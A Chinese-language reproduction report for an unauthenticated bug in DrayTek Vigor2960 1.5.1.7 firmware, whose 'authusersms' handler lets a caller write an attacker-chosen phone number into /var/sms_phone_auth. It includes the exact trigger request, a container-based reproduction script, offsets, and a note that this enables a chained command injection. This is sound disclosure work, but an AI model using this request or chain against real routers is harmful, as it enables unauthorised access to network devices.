# VULN-authusersms-sms-phone-auth-write —— DrayTek Vigor2960 1.5.1.7 未认证 `action=authusersms` 把攻击者电话号码写入 `/var/sms_phone_auth`（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `authusersms` 处理器（vaddr 0x1cea8）。门户启用（`general_conf.base.status=enable`）时该处理器无需会话：它把 base64 解码后的 `formuserphonenumber` 经 0xac80 过滤后作为第一参数，执行
  `/sbin/portal_sms_send.sh '<phone>' '<otp>' '<REMOTE_ADDR>' '<c1>' '<c2>' '<c3>'`（`snprintf` 0x151c4，模板 0x36a98，`run_command` 0x151cc）
  该脚本在配置了 SMS provider（`config_sms.<profile>.service_name=customized`、`sms_api=<url>`、`quota>0`）且 SMS API 返回非空正文时，把 `$number $phone_mac $phone_time` **追加**进 `/var/sms_phone_auth`（第 233 行 `echo $number $phone_mac $phone_time >> /var/sms_phone_auth`）。全程没有会话校验、没有 OTP 校验、没有默认限速
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，
  `action=authusersms&formuserphonenumber=base64(13921133520)&custom1=a&custom2=b&custom3=c&URL=http://example.com/&HOST=http://example.com/&rtick=1`
- 可观察现象（对照 → 触发）：
  - 对照（删掉 `general_conf.base.sms_provider`）：同一请求 → HTTP 200 meta refresh 页；号码 `13914211040` **没有**进 `/var/sms_phone_auth`
  - 触发（`sms_provider=w7test`）：HTTP 200 meta refresh 页；`/var/sms_phone_auth` 新增行 `13921133520 1797913302`（该号码触发前不在文件里），`config_sms.w7test.quota` 50 → 49
- 证据（本目录）：
  - `evidence/VULN-authusersms-sms-phone-auth-write.pcap` —— 26 帧真实 dumpcap 抓包（sha256 `86a659027bbe094c6d5df71b95f5facaf0291f40107f1d2fc1d3c8839fbf8179`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-authusersms-sms-phone-auth-write.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件 1：门户启用（`general_conf.base.status=enable`）
- 前置条件 2：设备配置了 SMS provider（本实验用 `config_sms.w7test`：`service_name=customized`、`sms_api=http://127.0.0.1/help_default.html`、`quota=50`，并设 `general_conf.base.sms_provider=w7test`）。`sms_api` 指向**容器自身 lighttpd 的页面**，不出网（见 §3）
- 脚本只有在 SMS API 返回**非空**正文时才继续：`update_output=$(wget-ssl -O - "$final_url")`，`if [ "$update_output" ]`；随后 `quota` 自减并 commit，再写入 `/var/sms_phone_auth`
- 仿真环境缺 `/proc/net/arp`，`phone_mac` 为空 → 追加行只有两个字段 `<phone> <epoch>`（真机为三字段 `<phone> <mac> <epoch>`）
- 该写入正是 `action=authuser` 的 `PHONENUMBER` 前置条件；把该号码随后用于 `VULN-authuser-sms-password-cmdinj` 的注入即为完整链路（hunt 阶段已验证），本 PoC 只验证写入本身
- 不在本报告范围：真机；对外部 SMS 网关发包（本实验全部指向容器 127.0.0.1）；`quota` 被消耗（未认证 SMS 滥用）的单独报告

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`uci set general_conf.base.status=enable`；`config_sms.w7test`（service_name=customized、sms_api=http://127.0.0.1/help_default.html、quota=50）；`general_conf.base.sms_provider=w7test`（触发时）
- `sms_api` 指向容器内 127.0.0.1 的 lighttpd 静态页 `help_default.html`（1086 字节），不访问外部网络

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-authusersms-sms-phone-auth-write.py" \
     --target http://127.0.0.1:18096 --cve VULN-authusersms-sms-phone-auth-write \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-authusersms-sms-phone-auth-write.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并用 nonce 派生两个不同的 11 位号码，避免与历史行冲突）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-authusersms-sms-phone-auth-write.pcap`，26 帧，sha256 `86a659027bbe094c6d5df71b95f5facaf0291f40107f1d2fc1d3c8839fbf8179`
- 本次运行 nonce：`RV-ae2f8685c9f610f7fa56eae7`（见 `MANIFEST.json`；PCAP 里可检索到 2 处，即两个请求的 `X-Repro-Nonce` 头）；`verified_at`：`2026-12-22T04:22:16Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:21:31Z`，stopped_at=`2026-12-22T04:21:43Z`，tag=`rv-VULN-authusersms-sms-phone-auth-write-1797913291-2562734`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-ae2f8685c9f610f7fa56eae7`
- 复核：`capinfos evidence/VULN-authusersms-sms-phone-auth-write.pcap`；`grep -a 'RV-ae2f8685c9f610f7fa56eae7' evidence/VULN-authusersms-sms-phone-auth-write.pcap`
- 逐流摘要（`tshark -r evidence/VULN-authusersms-sms-phone-auth-write.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（对照：`sms_provider` 未设，`formuserphonenumber=base64(13914211040)`） | 8: 200 |
| 18 | POST `/cgi-bin/mainfunction.cgi`（触发：`sms_provider=w7test`，`formuserphonenumber=base64(13921133520)`） | 22: 200 |

### 5.2 关键响应 / 容器观察

- 对照（`uci get general_conf.base.sms_provider` 为空）：HTTP 200 meta-refresh 页；`/var/sms_phone_auth` 中不含 `13914211040`
- 触发（`sms_provider=w7test`）：HTTP 200 meta-refresh 页；`docker exec <容器> chroot /fw grep 13921133520 /var/sms_phone_auth` 命中行 `13921133520 1797913302`（触发前该号码不在文件中）；同时 `uci get config_sms.w7test.quota` 由 50 变为 49
- `portal_sms_send.sh` 的 `wget-ssl` 目标 `http://127.0.0.1/help_default.html` 是容器内 lighttpd 页面（1086 字节，200 OK），日志可见 `written to stdout [1086/1086]`，全程不出容器
- `/var` 在 chroot 内是指向 `/tmp` 的符号链接，故 `/var/sms_phone_auth` 即容器里 `/fw/tmp/sms_phone_auth`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | `uci get general_conf.base.status`；`config_sms.w7test` | `enable`；service_name=customized、sms_api 指向容器本地页、quota>0 | 符合（PoC 幂等设置） |
| 对照 | `sms_provider` 删除 + `formuserphonenumber=base64(13914211040)` | 号码不写入文件 | HTTP 200，文件不含该号码 |
| 触发 | `sms_provider=w7test` + `formuserphonenumber=base64(13921133520)` | 号码出现在 `/var/sms_phone_auth`，quota 减少 | HTTP 200，文件新增 `13921133520 1797913302`，quota 50 → 49 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- SMS API 只指向容器内 lighttpd 静态页；未访问外部 SMS 网关，也未验证真实网关行为
- 仿真缺 `/proc/net/arp`，追加行为两字段 `<phone> <epoch>`；真机三字段未验证
- 未在本次 PoC 里重跑「写入号码 → authuser SMS 命令注入」的整链（hunt 已用同样机制验证过；该注入另见 `VULN-authuser-sms-password-cmdinj`）
- 未测「无认证限速导致的 SMS 配额耗尽」（hunt 记录为 SUSPECTED，不在本报告范围）
- 未测 `/var/sms_phone_auth` 不存在时的限速跳过行为（本 PoC 中该文件已存在，写入仍成功，说明 `sms_restrict_time` 无默认值时限速不生效）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-authusersms-sms-phone-auth-write.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `authusersms` vaddr 0x1cea8（file offset 0x14ea8）；状态闸 0x14fb4；sink `snprintf` 0x151c4（模板 0x36a98）+ `run_command` 0x151cc（0x16e64）
- `/sbin/portal_sms_send.sh`：line 68–71 `sms_provider`/`sms_message`；line 81 `service_name`；line 139–142 `customized` 分支取 `sms_api`；line 172–177 quota 检查；line 201–205 wget 与判空；line 220–223 quota 自减并 commit；line 227–238 追加 `/var/sms_phone_auth`
- 相关缺陷：`VULN-authuser-sms-password-cmdinj`（该号码前置条件对应的命令注入）、`VULN-portallog-username-pathtrav`（同分支日志路径穿越）
